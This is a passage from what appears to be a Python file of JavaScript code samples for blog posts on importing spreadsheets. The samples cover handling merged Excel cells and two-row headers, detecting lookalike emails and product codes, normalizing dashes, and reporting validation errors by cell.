  for (const m of merges) {
    if (m.bottom < firstData) continue; // in or above the header row
    if (m.top >= rows.length) continue;  // below the last row: nothing to read
    if (m.left >= width) continue;       // right of the table, such as a logo box
    if (m.top < firstData) {
      // A header cell merged down into the data. Harmless only if those rows are empty.
      const into = rows.slice(firstData, m.bottom + 1);
      if (!into.every(blank)) {
        const reason = "runs from the header into the data; the header may have two rows";
        problems.push({ range: m.address, reason });
      }
      continue;
    }
    const value = rows[m.top][m.left];
    const last = Math.min(m.bottom, rows.length - 1);
    // The user sees only the first cell's value. A value stored in another cell of
    // the range is hidden in Excel, so it is reported and not imported.
    for (let r = m.top; r <= last; r++) {
      for (let c = m.left; c <= m.right; c++) {
        if ((r === m.top && c === m.left) || isEmpty(rows[r][c])) continue;
        problems.push({ range: m.address, reason: `hides ${JSON.stringify(rows[r][c])} in ${excelAddress(r, c)}` });
        rows[r][c] = "";
      }
    }
    const height = last - m.top + 1; // rows that exist, if the merge runs past the end
    const span = m.right - m.left + 1;
    if (span === 1 && isLabel(value)) {
      // Text in one column over several rows: a group label. Copy it down, except
      // into rows that are empty in the file (those are skipped, not imported).
      const filled = [];
      for (let r = m.top + 1; r <= last; r++) {
        if (blank(rows[r])) continue;
        rows[r][m.left] = value;
        filled.push(excelAddress(r, m.left));
      }
      if (filled.length > 0) {
        notes.push({ range: m.address, reason: `${JSON.stringify(value)} copied into ${filled.join(", ")}` });
      }
    } else if (span === 1) {
      // A number, date or boolean over several rows, such as one total for two
      // invoice lines. Copying it would count it twice.
      if (!isEmpty(value) && last > m.top) {
        problems.push({ range: m.address, reason: `covers ${height} rows; ${JSON.stringify(value)} is read into ${excelAddress(m.top, m.left)} only` });
      }
    } else if (m.left === 0 && m.right >= width - 1) {
      // One cell across the whole table: a title, a section name or a footnote.
      for (let r = m.top; r <= last; r++) skipRows.add(r);
      const first = origin.r + m.top + 1;
      const where = last > m.top ? `rows ${first}-${origin.r + last + 1}` : `row ${first}`;
      // Text is skipped quietly; a number across the table (a grand total?) is reported.
      const list = isLabel(value) || isEmpty(value) ? notes : problems;
      list.push({ range: m.address, reason: `${where} skipped: ${JSON.stringify(value)} spans the table` });
    } else if (!isEmpty(value)) {
      // Several columns but not the whole table: the value belongs to one of them,
      // and only the user knows which. An empty merge, kept for layout, is left alone.
      const size = height > 1 ? `${height} rows and ${span} columns` : `${span} columns`;
      problems.push({ range: m.address, reason: `covers ${size}; ${JSON.stringify(value)} is read into ${excelAddress(m.top, m.left)} only` });
    }
  }
  return { notes, problems, skipRows };
}
'''

MD_TABLE = r'''// Reads an .xlsx file with a one-row header into records.
// headerTop: index of the header row, counted from the first row of the stored
// range (0 for most files). The header row must not be merged across columns.
function readMergedTable(bytes, headerTop = 0) {
  const { rows, merges, origin } = readXlsx(bytes);
  const headerCell = (c) => XLSX.utils.encode_cell({ r: origin.r + headerTop, c: origin.c + c });
  const columns = (rows[headerTop] ?? []).map((name) => String(name).trim());
  const width = columns.findLastIndex((name) => name !== "") + 1;
  if (width === 0) {
    const reason = "the header row has no column names; if the header is lower, pass its index as headerTop";
    return { columns: [], records: [], notes: [], problems: [{ range: headerCell(0), reason }] };
  }
  const problems = [];
  // A header cell merged across columns ("Q1" over C1:D1) means a header with two
  // or more rows. This code reads one header row, so it reports the file instead.
  for (const m of merges) {
    if (m.top <= headerTop && m.bottom >= headerTop && m.right > m.left && m.left < width) {
      problems.push({ range: m.address, reason: "header cell merged across columns; this code reads a one-row header only" });
    }
  }
  if (problems.length > 0) return { columns: [], records: [], notes: [], problems };

  const firstData = headerTop + 1;
  const filled = fillMerges(rows, merges, firstData, width, origin);
  problems.push(...filled.problems);
  const isData = (r) => r >= firstData && !filled.skipRows.has(r) &&
    !rows[r].slice(0, width).every(isEmpty);
  columns.length = width;
  columns.forEach((name, c) => {
    if (name === "" && rows.some((row, r) => isData(r) && !isEmpty(row[c]))) {
      problems.push({ range: headerCell(c), reason: "has data but no column name" });
    }
  });
  const seen = new Set();
  columns.forEach((name, c) => {
    if (name === "") return;
    // "Email" and "email" would become one field in most mappings: report it.
    if (seen.has(name.toLowerCase())) {
      problems.push({ range: headerCell(c), reason: `repeats the column name ${JSON.stringify(name)}` });
    }
    seen.add(name.toLowerCase());
  });

  const records = [];
  rows.forEach((row, r) => {
    if (!isData(r)) return;
    // Object.fromEntries defines own properties, so a column named "__proto__" is safe.
    // With a repeated name, the later column wins; the problem above says so.
    const values = Object.fromEntries(
      columns.flatMap((name, c) => (name ? [[name, row[c] ?? ""]] : [])));
    records.push({ row: origin.r + r + 1, values }); // the row number the user sees in Excel
  });
  return { columns: columns.filter((name) => name !== ""), records, notes: filled.notes, problems };
}
'''

MD_EXAMPLE = r'''let table;
try {
  table = readMergedTable(await file.arrayBuffer());
} catch (error) {
  // readXlsx throws a TypeError for a file that is not .xlsx,
  // and SheetJS throws for a damaged one.
  // Log the original error, so a bug in your own code is not mistaken for a bad file.
  console.error(error);
  const reason = "the file could not be read as .xlsx";
  table = { columns: [], records: [], notes: [], problems: [{ range: null, reason }] };
}
const { columns, records, notes, problems } = table;

records.map((r) => `${r.row}: ${r.values.Region}, ${r.values.Rep}`);
// [ '2: North, Ana', '3: North, Bo', '4: North, Cy', '5: South, Di' ]
notes.map((n) => `${n.range}: ${n.reason}`);
// [ 'A2:A4: "North" copied into A3, A4',
//   'A6:D6: row 6 skipped: "Note: amounts in EUR" spans the table' ]
problems; // []
'''

MD_PROBLEMS = r'''// Invoices.xlsx: header Customer, Invoice, Line, Amount (A1:D1). Merged in the data:
// "Acme" over A2:A3, 150 over D2:D3 (one amount for two lines),
// and "Paid by card, see note" over B4:C4.
problems.map((p) => `${p.range}: ${p.reason}`);
// [ 'D2:D3: covers 2 rows; 150 is read into D2 only',
//   'B4:C4: covers 2 columns; "Paid by card, see note" is read into B4 only' ]
records[1].values; // { Customer: 'Acme', Invoice: 'INV-7', Line: 'Shipping', Amount: '' }
'''

TH_PROBLEM = r'''// Sales.xlsx: "Q1" is merged over C1:D1, "Q2" over E1:F1,
// "Region" over A1:A2 and "Rep" over B1:B2.
const sheet = workbook.Sheets[workbook.SheetNames[0]];
const records = XLSX.utils.sheet_to_json(sheet, { defval: "" });
Object.keys(records[0]).join(", "); // 'Region, Rep, Q1, __EMPTY, Q2, __EMPTY_1'
records[0].Q1;                      // 'Revenue'  (header row 2, read as data)
records.length;                     // 4  (three sales rows plus that one)
'''

TH_READ = r'''// npm install https://cdn.sheetjs.com/xlsx-0.20.3/xlsx-0.20.3.tgz
import * as XLSX from "xlsx";

// Reads a sheet whose header has two rows: group labels such as "Q1" in the
// first row, over the columns they group, and names such as "Revenue" under
// them. Returns { columns, records }, or throws an Error whose `problems`
// list has one line per header cell to fix, starting with its Excel address.
export function readTwoRowTable(sheet) {
  const fail = (problems) =>
    Object.assign(new Error(problems.join("\n")), { problems });
  if (!sheet?.["!ref"]) throw fail(["the sheet is empty"]);
  const { s, e } = XLSX.utils.decode_range(sheet["!ref"]);
  const text = (r, c) => {
    const cell = sheet[XLSX.utils.encode_cell({ r, c })];
    return String(cell?.w ?? cell?.v ?? "").replace(/\s+/g, " ").trim();
  };
  const top = [], below = [], problems = [];
  for (let c = s.c; c <= e.c; c++) {
    top[c] = text(s.r, c);
    below[c] = text(s.r + 1, c);
  }

  // A merged cell stores its value in its first cell only: copy it across.
  for (const m of sheet["!merges"] ?? []) {
    const outside = m.e.r < s.r || m.s.r > s.r + 1 || m.e.c < s.c || m.s.c > e.c;
    if (outside) continue; // above the header, in the data, or beside the table
    const where = XLSX.utils.encode_range(m);
    if (m.s.r < s.r) problems.push(`${where}: starts above the header`);
    else if (m.s.r > s.r) problems.push(`${where}: merged in the second header row`);
    else if (m.e.r > s.r + 1) problems.push(`${where}: reaches below the header`);
    else if (m.s.c < s.c || m.e.c > e.c) problems.push(`${where}: crosses the table's edge`);
    else if (m.e.r === s.r && m.s.c <= s.c && m.e.c >= e.c) {
      problems.push(`${where}: spans the whole table; is it a title?`);
    } else {
      for (let c = m.s.c; c <= m.e.c; c++) {
        top[c] = top[m.s.c];
        if (m.e.r === s.r + 1) below[c] = ""; // merged down, like "Region"
      }
    }
  }

  // At least one group label must cover two columns that have names under
  // them. Without one, row 2 is probably data under a one-row header.
  let hasGroup = false;
  for (let c = s.c + 1; c <= e.c; c++) {
    if (top[c] && top[c] === top[c - 1] && below[c] && below[c - 1]) hasGroup = true;
  }
  if (!hasGroup) {
    problems.push(`row ${s.r + 1}: no group label covers two columns; ` +
      "is this a one-row header?");
  }

  const columns = [];
  for (let c = s.c; c <= e.c; c++) {
    const at = XLSX.utils.encode_cell({ r: s.r + 1, c });
    const name = [top[c], below[c]].filter(Boolean).join(" ");
    let hasData = false;
    for (let r = s.r + 2; r <= e.r && !hasData; r++) hasData = text(r, c) !== "";
    const lower = name.toLowerCase();
    if (!name && hasData) {
      problems.push(`${at}: the column has data but no name`);
    } else if (name && !top[c]) {
      problems.push(`${at}: "${name}" has no group label above it`);
    } else if (name && columns.some((n) => n?.toLowerCase() === lower)) {
      problems.push(`${at}: "${name}" is used twice`);
    }
    columns.push(name || null); // null: an empty column, left out of the records
  }
  if (problems.length) throw fail(problems);

  const records = XLSX.utils.sheet_to_json(sheet, {
    header: columns, range: s.r + 2, defval: "" });
  return { columns: columns.filter(Boolean), records };
}
'''

TH_EXAMPLE = r'''import * as XLSX from "xlsx";
import { readTwoRowTable } from "./read-two-row-table.js";

const workbook = XLSX.read(await file.arrayBuffer());
const sheet = workbook.Sheets[workbook.SheetNames[0]];
try {
  const { columns, records } = readTwoRowTable(sheet);
  // columns: Region, Rep, Q1 Revenue, Q1 Cost, Q2 Revenue, Q2 Cost
  // records[1]: { Region: 'North', Rep: 'Bo', 'Q1 Revenue': 90, 'Q1 Cost': 50,
  //                'Q2 Revenue': 80, 'Q2 Cost': 40 }
  showPreview(columns, records);
} catch (error) {
  showProblems(error.problems ?? [String(error)]); // one line per cell to fix
}
'''

TH_REFUSED = r'''// The same report with "Q1" and "Q2" centered over their columns, not merged.
// Each label sits in C1 or E1 alone, so readTwoRowTable throws:
row 1: no group label covers two columns; is this a one-row header?
D2: "Cost" has no group label above it
F2: "Cost" has no group label above it
'''

# --- blog/find-lookalike-duplicate-emails-javascript ---
LE_PROBLEM = r'''const stored = ["bo@example.com", "bob@example.com"];
const imported = ["bo@ex\u0430mple.com", "b0b@example.com"];

imported.filter((email) => stored.includes(email)); // [] - no duplicates found
'''

LE_PARSE = r'''// Reads Unicode's confusables.txt into a Map from a character to its
// prototype: the character or short sequence that stands for its lookalikes.
function parseConfusables(text) {
  const prototypes = new Map();
  const toChars = (hex) =>
    String.fromCodePoint(...hex.split(" ").map((code) => parseInt(code, 16)));
  text.split(/\r?\n/).forEach((line, i) => {
    const data = line.split("#")[0].trim();
    if (data === "") return; // a comment or a blank line
    const fields = data.split(";").map((field) => field.trim());
    const valid = fields.length === 3 &&
      /^[0-9A-F]{4,6}$/.test(fields[0]) &&
      /^[0-9A-F]{4,6}( [0-9A-F]{4,6})*$/.test(fields[1]);
    if (!valid) throw new Error(`confusables.txt line ${i + 1}: not an entry`);
    prototypes.set(toChars(fields[0]), toChars(fields[1]));
  });
  if (prototypes.size === 0) throw new Error("confusables.txt: no entries");
  return prototypes;
}
'''

LE_LOAD = r'''// Browser: serve your copy of the file with your app and parse it once.
const response = await fetch("/data/confusables.txt");
if (!response.ok) throw new Error(`confusables.txt: HTTP ${response.status}`);
const prototypes = parseConfusables(await response.text());
'''

LE_SKELETON = r'''// Zero-width space, soft hyphen and other characters that show nothing.
const IGNORABLE = /\p{Default_Ignorable_Code_Point}/u;

// The UTS #39 skeleton of left-to-right text. Two values look alike when
// their skeletons are equal. Compare skeletons; never show or store them
// in place of the value.
function skeleton(text, prototypes) {
  let result = "";
  for (const char of text.normalize("NFD")) {
    if (IGNORABLE.test(char)) continue;
    result += prototypes.get(char) ?? char;
  }
  return result.normalize("NFD");
}
'''

LE_CLEAN = r'''// One cleaning rule for every email you compare: imported, stored or keyed.
// NFC makes "e" + a separate accent mark equal to the single character.
// Lowercasing the whole address is a product choice (see below).
// Accepts null and numbers, because cells can be empty or numeric.
function cleanEmail(value) {
  if (value == null) return "";
  return String(value).normalize("NFC").trim().toLowerCase();
}

// The key two emails must share to look alike. The skeleton is lowercased
// too, because confusables.txt maps the digit 0 to a capital O.
function emailKey(value, prototypes) {
  return skeleton(cleanEmail(value), prototypes).toLowerCase();
}
'''

LE_FIND = r'''// Finds imported emails that look like a stored email or another row,
// but are not equal to it. Exact duplicates are left to your normal check.
function findLookalikeEmails(column, prototypes, stored = []) {
  const storedSet = new Set(stored.map(cleanEmail).filter(Boolean));
  const emails = column.map(cleanEmail);
  const keys = emails.map((email) => emailKey(email, prototypes));

  // Group every different spelling by its skeleton.
  const groups = new Map(); // skeleton -> Set of spellings
  const add = (key, email) => {
    if (!groups.has(key)) groups.set(key, new Set());
    groups.get(key).add(email);
  };
  for (const email of storedSet) add(emailKey(email, prototypes), email);
  emails.forEach((email, i) => add(keys[i], email));

  const problems = [];
  emails.forEach((email, index) => {
    if (email === "" || storedSet.has(email)) return; // empty, or stored exactly
    const key = keys[index];
    // An empty key means only invisible characters: the cell looks empty but is not.
    const looksLike = key === "" ? [] : [...groups.get(key)].filter((other) => other !== email);
    if (key !== "" && looksLike.length === 0) return;
    const knownMatches = looksLike.filter((other) => storedSet.has(other));
    problems.push({ index, email, looksLike, knownMatches, oddChars: oddChars(email, looksLike) });
  });
  return problems;
}

// Characters outside printable ASCII that the email has more of than every
// spelling it looks like: usually the ones the user has to retype.
function oddChars(email, looksLike) {
  const count = (text, char) => text.split(char).length - 1;
  const unusual = [...new Set(email.match(/[^\x20-\x7e]/gu) ?? [])];
  return unusual.filter((char) =>
    looksLike.every((other) => count(other, char) < count(email, char)));
}
'''

LE_EXAMPLE = r'''// Shows a character as its code point, so the user can see what to retype.
const codePoint = (char) =>
  "U+" + char.codePointAt(0).toString(16).toUpperCase().padStart(4, "0");

const stored = ["bo@example.com", "Bob@example.com", "m\u00fcller@example.de"];
const column = ["bo@ex\u0430mple.com", "B0B@example.com", "rn\u00fcller@example.de", "kim@example.com"];

for (const problem of findLookalikeEmails(column, prototypes, stored)) {
  const row = problem.index + 2; // header in row 1, no rows skipped
  const odd = problem.oddChars.map(codePoint).join(" ") || "none";
  console.log(`Row ${row}: looks like ${problem.looksLike.join(", ")}; odd: ${odd}`);
}
// Row 2: looks like bo@example.com; odd: U+0430
// Row 3: looks like bob@example.com; odd: none
// Row 4: looks like müller@example.de; odd: none
'''

LE_STORED = r'''// Save emailKey(email, prototypes) in an indexed column next to each
// stored email, computed by the same code as the import.

// On import: the keys of the column, without repeats or empty cells.
const importKeys = [...new Set(column.map((email) => emailKey(email, prototypes)))]
  .filter((key) => key !== "");

// Ask your database for the stored emails whose key is in importKeys
// (for example WHERE email_key = ANY($1)), then pass them as stored:
// findLookalikeEmails(column, prototypes, storedMatches);
'''

ND_PROBLEM = r'''const stored = ["AB-200", "SKU-10"];
const imported = [
  "AB\u2013200",  // en dash
  "AB\u2212200",  // minus sign
  "SKU\u30fc10",  // Japanese long vowel mark
];

imported.filter((code) => stored.includes(code)); // [] - none match
'''

ND_FUNCTION = r'''// Characters that mean the hyphen wherever they appear in a code.
const ALWAYS_HYPHEN = new Set([
  "\u2010", // hyphen
  "\u2011", // non-breaking hyphen
  "\u2012", // figure dash
  "\u2013", // en dash
  "\u2014", // em dash
  "\u2015", // horizontal bar
  "\u2212", // minus sign
  "\u207b", // superscript minus
  "\u208b", // subscript minus
  "\ufe31", // vertical em dash (NFKC gives the em dash)
  "\ufe32", // vertical en dash (NFKC gives the en dash)
  "\ufe58", // small em dash
  "\ufe63", // small hyphen-minus
  "\uff0d", // full-width hyphen-minus
]);

// Letters that look like a dash. They mean the hyphen only between two
// ASCII letters or digits; elsewhere they are part of a Japanese word.
const HYPHEN_BETWEEN_ASCII = new Set([
  "\u30fc", // long vowel mark (katakana-hiragana prolonged sound mark)
  "\uff70", // its half-width form
]);

const isAsciiAlnum = (char) => /^[A-Za-z0-9]$/.test(char ?? "");
const codePoint = (char) =>
  "U+" + char.codePointAt(0).toString(16).toUpperCase().padStart(4, "0");

// Returns the code with lookalike dashes replaced by "-", the code points
// it replaced, and dash-like characters it left alone for a person to check.
function normalizeDashes(code) {
  const chars = [...String(code ?? "")]; // split by code point, not UTF-16 unit
  const replaced = new Set();
  const unsure = new Set();
  const result = chars.map((char, i) => {
    if (ALWAYS_HYPHEN.has(char)) {
      replaced.add(codePoint(char));
      return "-";
    }
    if (HYPHEN_BETWEEN_ASCII.has(char)) {
      const before = isAsciiAlnum(chars[i - 1]);
      const after = isAsciiAlnum(chars[i + 1]);
      if (before && after) {
        replaced.add(codePoint(char));
        return "-";
      }
      if (before || after) unsure.add(codePoint(char)); // "SKU\u30fc" or "\u30fcSKU"
      return char;
    }
    if (char !== "-" && /\p{Dash}/u.test(char)) unsure.add(codePoint(char));
    return char;
  });
  return { code: result.join(""), replaced: [...replaced], unsure: [...unsure] };
}
'''

ND_USE = r'''// Your code format, checked after the dashes are fixed.
const CODE_PATTERN = /^[A-Za-z0-9]+(-[A-Za-z0-9]+)*$/;

function checkCodeCell(value) {
  const typed = String(value ?? "").trim();
  // NFKC first: it turns full-width letters and digits into ASCII,
  // so a long vowel mark between them has ASCII neighbours.
  const { code, unsure } = normalizeDashes(typed.normalize("NFKC"));
  if (unsure.length > 0) return { error: `unclear dash ${unsure.join(" ")}` };
  if (!CODE_PATTERN.test(code)) return { error: "not a valid code" };
  // Compare with what the user typed, so the note also covers NFKC changes.
  const gone = [...new Set(typed)].filter((char) => !code.includes(char));
  return { code, note: gone.length > 0 ? `replaced ${gone.map(codePoint).join(" ")}` : "" };
}

const column = [
  "AB\u2013200",
  "\uff33\uff2b\uff35\u30fc\uff11\uff10", // full-width letters and digits
  "AB\u301c12",   // wave dash
  "AB\uff5e12",   // full-width tilde
  "SKU\u30fc",    // long vowel mark at the end
];
for (const value of column) console.log(JSON.stringify(checkCodeCell(value)));
// {"code":"AB-200","note":"replaced U+2013"}
// {"code":"SKU-10","note":"replaced U+FF33 U+FF2B U+FF35 U+30FC U+FF11 U+FF10"}
// {"error":"unclear dash U+301C"}
// {"error":"not a valid code"}
// {"error":"unclear dash U+30FC"}
'''

ND_DASH_REGEX = r'''// Tempting, but wrong for codes: misses the long vowel mark,
// and turns a wave dash into a hyphen without asking.
const naive = (code) => code.replace(/\p{Dash}/gu, "-");

naive("SKU\u30fc10"); // "SKU\u30fc10" - unchanged
naive("AB\u301c12");  // "AB-12"
'''

# --- blog/catch-letter-digit-mixups-product-codes-javascript ---
LD_PROBLEM = r'''const stored = ["SKU-10", "AB-200"];
const imported = ["SKU-IO", "sku-lo", "AB-2OO"]; // letters I, l and O, not digits

imported.filter((code) => stored.includes(code.toUpperCase())); // [] - none match
'''

LD_KEY = r'''// Letters people type for a digit. Codes are compared in uppercase,
// so a lowercase l (which looks like 1) arrives here as "L".
const LOOKALIKES = { O: "0", I: "1", L: "1" };

// Opt-in: S, B and Z are common letters in codes, so these pairs give more
// false alarms. Add them when you see these mixups in your own files.
const MORE_LOOKALIKES = { S: "5", B: "8", Z: "2" };

// Codes that differ only by lookalike characters get the same key.
// Use it to compare codes, never to save or show them.
function lookalikeKey(code, map = LOOKALIKES) {
  return [...code.toUpperCase()].map((char) => map[char] ?? char).join("");
}
'''

LD_CHECK = r'''// Your code format: ASCII letters and digits in groups joined by single hyphens.
const CODE_PATTERN = /^[A-Za-z0-9]+(-[A-Za-z0-9]+)*$/;

// codes: the cells of the imported code column, in file order.
// stored: the codes already in your database.
// Returns one result per cell, in the same order, with a status:
//   "match"     - the code is stored (ignoring case)
//   "lookalike" - not stored, but looks like a stored code or another cell's code
//   "new"       - not stored and looks like nothing else
//   "error"     - empty, or not in your code format
function checkProductCodes(codes, stored, map = LOOKALIKES) {
  const storedCodes = new Set();
  const storedByKey = new Map(); // key -> stored codes with that key
  for (const value of stored) {
    const code = String(value).trim().toUpperCase();
    if (storedCodes.has(code)) continue;
    storedCodes.add(code);
    const key = lookalikeKey(code, map);
    if (!storedByKey.has(key)) storedByKey.set(key, []);
    storedByKey.get(key).push(code);
  }

  const cells = codes.map((value) => {
    const typed = String(value ?? "").trim();
    if (typed === "") return { status: "error", message: "empty" };
    // Test the format before uppercasing: toUpperCase turns some
    // non-ASCII letters, such as the dotless "\u0131", into ASCII ones.
    if (!CODE_PATTERN.test(typed)) return { status: "error", message: "not a valid code" };
    return { code: typed.toUpperCase() };
  });

  // Cells whose code is not stored, grouped by key, to compare them with each other.
  const newByKey = new Map(); // key -> indexes into codes
  cells.forEach((cell, index) => {
    if (cell.status || storedCodes.has(cell.code)) return;
    const key = lookalikeKey(cell.code, map);
    if (!newByKey.has(key)) newByKey.set(key, []);
    newByKey.get(key).push(index);
  });

  return cells.map((cell) => {
    if (cell.status) return cell;
    const { code } = cell;
    if (storedCodes.has(code)) return { code, status: "match" };
    const key = lookalikeKey(code, map);
    const similarStored = storedByKey.get(key) ?? [];
    // Other cells spelled differently; exact repeats of this code are not listed.
    const similarCells = newByKey.get(key).filter((other) => cells[other].code !== code);
    if (similarStored.length === 0 && similarCells.length === 0) return { code, status: "new" };
    return { code, status: "lookalike", similarStored, similarCells };
  });
}
'''

LD_EXAMPLE = r'''const stored = ["SKU-10", "AB-200", "BOX-7"];
const column = ["sku-10", "SKU-IO", "B0X-7", "CD-11", "cd-1l", "CD-11", "", "SKU 10"];

checkProductCodes(column, stored).forEach((result, index) => {
  console.log(index, JSON.stringify(result));
});
// 0 {"code":"SKU-10","status":"match"}
// 1 {"code":"SKU-IO","status":"lookalike","similarStored":["SKU-10"],"similarCells":[]}
// 2 {"code":"B0X-7","status":"lookalike","similarStored":["BOX-7"],"similarCells":[]}
// 3 {"code":"CD-11","status":"lookalike","similarStored":[],"similarCells":[4]}
// 4 {"code":"CD-1L","status":"lookalike","similarStored":[],"similarCells":[3,5]}
// 5 {"code":"CD-11","status":"lookalike","similarStored":[],"similarCells":[4]}
// 6 {"status":"error","message":"empty"}
// 7 {"status":"error","message":"not a valid code"}
'''

LD_MESSAGE = r'''// headerRows: rows above the data in the file, so messages use the row
// numbers the user sees in Excel (index 0 with one header row is row 2).
// A code repeated on many rows is named once, with at most maxRows rows.
// results: everything checkProductCodes returned; result: one lookalike among them.
function lookalikeMessage(result, results, headerRows = 1, maxRows = 3) {
  if (result.status !== "lookalike") return "";
  const rowsByCode = new Map(); // other code -> its row numbers
  for (const index of result.similarCells) {
    const code = results[index].code;
    if (!rowsByCode.has(code)) rowsByCode.set(code, []);
    rowsByCode.get(code).push(index + headerRows + 1);
  }
  const parts = result.similarStored.map((code) => `existing code ${code}`);
  for (const [code, rows] of rowsByCode) {
    const more = rows.length > maxRows ? ` and ${rows.length - maxRows} more` : "";
    const label = rows.length > 1 ? "rows" : "row";
    parts.push(`${code} in ${label} ${rows.slice(0, maxRows).join(", ")}${more}`);
  }
  return `${result.code} looks like ${parts.join(", ")}. Check that it is the code you mean.`;
}

const results = checkProductCodes(column, stored);
lookalikeMessage(results[1], results);
// "SKU-IO looks like existing code SKU-10. Check that it is the code you mean."
lookalikeMessage(results[4], results);
// "CD-1L looks like CD-11 in rows 5, 7. Check that it is the code you mean."
'''

LD_GROUPS = r'''// Groups of stored codes that differ only by lookalike characters.
function storedLookalikeGroups(stored, map = LOOKALIKES) {
  const byKey = new Map(); // key -> Set of codes
  for (const value of stored) {
    const code = String(value).trim().toUpperCase();
    const key = lookalikeKey(code, map);
    if (!byKey.has(key)) byKey.set(key, new Set());
    byKey.get(key).add(code);
  }
  return [...byKey.values()].filter((group) => group.size > 1).map((group) => [...group]);
}

storedLookalikeGroups(["SKU-10", "SKU-IO", "sku-10", "AB-200"]);
// [["SKU-10", "SKU-IO"]]
'''

# --- blog/show-import-errors-by-cell-javascript ---
ERR_CHECKS = r'''// Each check gets the trimmed text of one cell and returns { value } or
// { error }. The error completes a sentence that starts with the field's label.
// isEmail also returns a key: the lowercase address that unique fields compare.
const isEmail = (text) =>
  /^[^\s@]+@[^\s@]+\.[^\s@]+$/.test(text)
    ? { value: text, key: text.toLowerCase() }
    : { error: "is not an email address" };

const isDate = (text) => {
  const m = /^(\d{4})-(\d{2})-(\d{2})$/.exec(text);
  if (!m) return { error: "is not a date in the form YYYY-MM-DD" };
  const [year, month, day] = [Number(m[1]), Number(m[2]), Number(m[3])];
  // setUTCFullYear, unlike Date.UTC, keeps years 0-99 as written.
  const date = new Date(0);
  date.setUTCFullYear(year, month - 1, day);
  // It turns 2026-02-31 into March 3, so compare the parts back.
  const same = date.getUTCFullYear() === year
    && date.getUTCMonth() === month - 1
    && date.getUTCDate() === day;
  return same ? { value: text } : { error: "is not a real date" };
};

const isWholeNumber = (min, max) => (text) => {
  if (!/^-?\d+$/.test(text)) return { error: "is not a whole number" };
  const n = Number(text);
  if (!Number.isSafeInteger(n)) return { error: n > 0 ? "is too large" : "is too small" };
  if (n < min || n > max) {
    const [low, high] = [min, max].map((x) => x.toLocaleString("en-US"));
    return { error: `must be between ${low} and ${high}` };
  }
  return { value: n };
};

const FIELDS = [
  { key: "name", label: "Name", required: true, check: (text) => ({ value: text }) },
  { key: "email", label: "Email", required: true, unique: true, check: isEmail },
  { key: "signupDate", label: "Signup date", check: isDate },
  { key: "seats", label: "Seats", check: isWholeNumber(1, 10000) },
];'''

ERR_VALIDATE = r'''// 0 -> "A", 25 -> "Z", 26 -> "AA"
const columnLetter = (i) =>
  (i >= 26 ? columnLetter(Math.floor(i / 26) - 1) : "")
  + String.fromCharCode(65 + (i % 26));

// rows: arrays of cell values from your parser (strings, numbers or empty).
// headerIndex: which entry of rows is the header.
// columns: { fieldKey: index in each row }, from your column mapping step.
// Leave unmapped fields out (not -1 or null).
// origin: the sheet cell of rows[0][0], 0-based; A1 is { row: 0, col: 0 }.
function validateRows(rows, headerIndex, columns, fields, options = {}) {
  const { origin = { row: 0, col: 0 }, maxErrors = 1000 } = options;
  const result = {
    fileErrors: [], errors: [], moreErrors: 0, valid: [], badRows: [] };
  for (const field of fields) {
    if (field.required && columns[field.key] === undefined) {
      result.fileErrors.push(`No column for the required field "${field.label}".`);
    }
  }
  if (result.fileErrors.length) return result;

  const mapped = fields.filter((f) => columns[f.key] !== undefined);
  // For each unique field: converted value -> the cell where it was first seen.
  const seen = new Map(
    mapped.filter((f) => f.unique).map((f) => [f.key, new Map()]));
  for (let i = headerIndex + 1; i < rows.length; i++) {
    const row = rows[i] ?? [];
    const texts = mapped.map((f) => String(row[columns[f.key]] ?? "").trim());
    // A row is blank when its mapped cells are empty; other columns are ignored.
    if (texts.every((t) => t === "")) continue;

    const rowNumber = origin.row + i + 1; // the number a spreadsheet app shows
    const data = {};
    let rowHasError = false;
    mapped.forEach((field, f) => {
      const column = origin.col + columns[field.key];
      const cell = columnLetter(column) + rowNumber;
      const text = texts[f];
      const report = (message, note) => {
        rowHasError = true;
        // Past maxErrors, errors are only counted, so the list stays small.
        if (result.errors.length < maxErrors) {
          result.errors.push({ cell, rowNumber, columnIndex: column, label: field.label,
            value: text, message, note });
        } else {
          result.moreErrors++;
        }
      };
      if (text === "") {
        if (field.required) report("is empty");
        else data[field.key] = null;
        return;
      }
      const checked = field.check(text);
      if ("error" in checked) {
        report(checked.error);
        return;
      }
      const earlier = seen.get(field.key);
      if (earlier) {
        // The first occurrence counts even if its own row has another error.
        const key = String(checked.key ?? checked.value);
        if (earlier.has(key)) {
          report("is a duplicate", `first seen in ${earlier.get(key)}`);
          return;
        }
        earlier.set(key, cell);
      }
      data[field.key] = checked.value;
    });
    if (rowHasError) result.badRows.push(rowNumber);
    else result.valid.push({ rowNumber, data });
  }
  if (!result.valid.length && !result.badRows.length) {
    result.fileErrors.push("The file has no data rows.");
  }
  return result;
}'''

ERR_SUMMARY = r'''// Rows [14, 15, 16, 20] -> [{ from: 14, to: 16 }, { from: 20, to: 20 }]
function rowRanges(rowNumbers) {
  const ranges = [];
  for (const n of rowNumbers) {
    const last = ranges[ranges.length - 1];
    if (last && n <= last.to) continue; // the same row twice
    if (last && n === last.to + 1) last.to = n;
    else ranges.push({ from: n, to: n });
  }
  return ranges;
}

// A cell value in quotes, with quotes and line breaks escaped, cut at max
// characters. Counting graphemes (what a reader sees as one character)
// means an emoji is never cut in half.
// Without Intl.Segmenter, it falls back to code points.
const graphemes = typeof Intl.Segmenter === "function"
  ? new Intl.Segmenter(undefined, { granularity: "grapheme" }) : null;
function quoteValue(text, max = 40) {
  const chars = graphemes
    ? Array.from(graphemes.segment(text), (part) => part.segment)
    : Array.from(text);
  const short = chars.length > max ? chars.slice(0, max - 1).join("") + "…" : text;
  return JSON.stringify(short);
}

// One line per column and message, ordered by the first cell of each line
// (top to bottom, then left to right), so the list reads like the sheet:
// 'Signup date is not a real date: C3, C8 (2 cells; C3 is "2026-02-31")'
function summarizeErrors(errors, { maxRanges = 4 } = {}) {
  const groups = new Map();
  // Errors you add yourself may come in any order, so sort a copy first.
  const sorted = [...errors]
    .sort((a, b) => a.rowNumber - b.rowNumber || a.columnIndex - b.columnIndex);
  for (const e of sorted) {
    const key = `${e.columnIndex} ${e.message}`;
    // A group keeps its first error's fields: that cell is the example.
    if (!groups.has(key)) groups.set(key, { ...e, rows: [] });
    const rows = groups.get(key).rows;
    // A cell reported twice with the same message counts once.
    if (rows[rows.length - 1] !== e.rowNumber) rows.push(e.rowNumber);
  }
  return [...groups.values()]
    .sort((a, b) => a.rowNumber - b.rowNumber || a.columnIndex - b.columnIndex)
    .map((g) => {
      const letter = columnLetter(g.columnIndex);
      const ranges = rowRanges(g.rows);
